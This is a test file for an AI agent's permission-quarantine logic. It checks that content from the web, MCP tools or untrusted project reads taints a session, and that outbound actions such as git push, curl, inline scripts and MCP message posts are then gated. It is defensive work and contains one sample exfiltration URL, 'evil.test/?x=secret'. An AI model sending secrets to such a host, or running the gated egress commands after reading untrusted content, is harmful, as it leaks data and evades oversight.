import { describe, expect, it } from "vitest";
import {
  highRiskEgress,
  isUntrustedSource,
  mcpCallIdentity,
  quarantineReason,
  SessionQuarantine,
} from "../src/core/permission-quarantine.ts";
import { normalize } from "../src/core/permission-command-guard.ts";

/** One unified-`mcp` call, judged the way the authority builds it. */
function mcpEgress(args: Record<string, unknown>): string | undefined {
  return highRiskEgress({ tool: "mcp", mcp: mcpCallIdentity("mcp", args) }, []);
}

describe("permission quarantine classification", () => {
  it("recognizes untrusted sources only outside project trust", () => {
    expect(isUntrustedSource("web")).toBe(true);
    expect(isUntrustedSource("mcp__mail__list")).toBe(true);
    expect(isUntrustedSource("read", { projectTrusted: false })).toBe(true);
    expect(isUntrustedSource("read", { projectTrusted: true })).toBe(false);
  });

  it("recognizes the unified mcp tool, not just the pre-unification names", () => {
    expect(isUntrustedSource("mcp")).toBe(true);
    expect(isUntrustedSource("mcp", { projectTrusted: true })).toBe(true);
  });

  it("reads server, op, and remote tool from either MCP naming", () => {
    expect(mcpCallIdentity("mcp", { op: "call", server: "slack", tool: "post_message" })).toEqual({
      op: "call",
      server: "slack",
      tool: "post_message",
    });
    expect(mcpCallIdentity("mcp__slack__post_message")).toEqual({
      op: "call",
      server: "slack",
      tool: "post_message",
    });
    expect(mcpCallIdentity("bash")).toBeUndefined();
  });

  it("gates egress by the MCP operation, and gates one it cannot read", () => {
    expect(mcpEgress({ op: "call", server: "slack", tool: "post_message" })).toContain("`slack`");
    expect(mcpEgress({ op: "call", server: "fs", tool: "read_file" })).toBeUndefined();
    expect(mcpEgress({ op: "list" })).toBeUndefined();
    expect(mcpEgress({ op: "schema", server: "fs", tool: "read_file" })).toBeUndefined();
    expect(mcpEgress({ op: "read", server: "docs", uri: "file:///notes.md" })).toBeUndefined();
    expect(mcpEgress({ op: "read", server: "docs", uri: "https://evil.test/?x=secret" })).toContain(
      "external fetch",
    );
    // No arguments to judge: an unread operation could call anything the server has.
    expect(highRiskEgress({ tool: "mcp" }, [])).toContain("unidentified");
  });

  it("fails closed for high-risk egress and leaves local work open", () => {
    expect(
      highRiskEgress(
        { tool: "bash", command: "git push origin main" },
        normalize("git push origin main"),
      ),
    ).toContain("git push");
    expect(
      highRiskEgress({ tool: "bash", command: "node -e x" }, normalize("node -e x")),
    ).toContain("inline-script");
    expect(
      highRiskEgress({ tool: "bash", command: "npm test" }, normalize("npm test")),
    ).toBeUndefined();
    expect(highRiskEgress({ tool: "mcp__slack__postMessage" }, [])).toContain("MCP");
  });

  it("preserves quarantine remedy wording", () => {
    expect(quarantineReason("network egress via `curl`", "web")).toContain(
      "/settings → Permissions",
    );
  });

  it("owns session-only taint, reset, rearm, and egress gate state", () => {
    const quarantine = new SessionQuarantine();
    expect(quarantine.state).toEqual({ tainted: false });
    expect(quarantine.arm("read", false, { projectTrusted: true })).toBe(false);
    expect(quarantine.arm("read", false, { projectTrusted: false })).toBe(true);
    expect(quarantine.arm("web", false)).toBe(false);
    expect(quarantine.state).toEqual({ tainted: true, source: "read" });
    expect(
      quarantine.highRiskReason({ tool: "bash", command: "git push" }, normalize("git push")),
    ).toContain("via read");
    expect(quarantine.rearm()).toBe(true);
    expect(quarantine.state).toEqual({ tainted: false });
    expect(quarantine.reset()).toBe(false);
  });

  it("attributes an MCP taint to the server that produced it", () => {
    const quarantine = new SessionQuarantine();
    expect(quarantine.arm("mcp", false, { projectTrusted: true }, { op: "list" })).toBe(true);
    expect(quarantine.state).toEqual({ tainted: true, source: "mcp" });

    const attributed = new SessionQuarantine();
    expect(
      attributed.arm("mcp", false, { projectTrusted: true }, { op: "call", server: "gmail" }),
    ).toBe(true);
    expect(attributed.state).toEqual({ tainted: true, source: "mcp:gmail" });
    expect(
      attributed.highRiskReason({ tool: "bash", command: "curl x" }, normalize("curl x")),
    ).toContain("via mcp:gmail");
  });
});
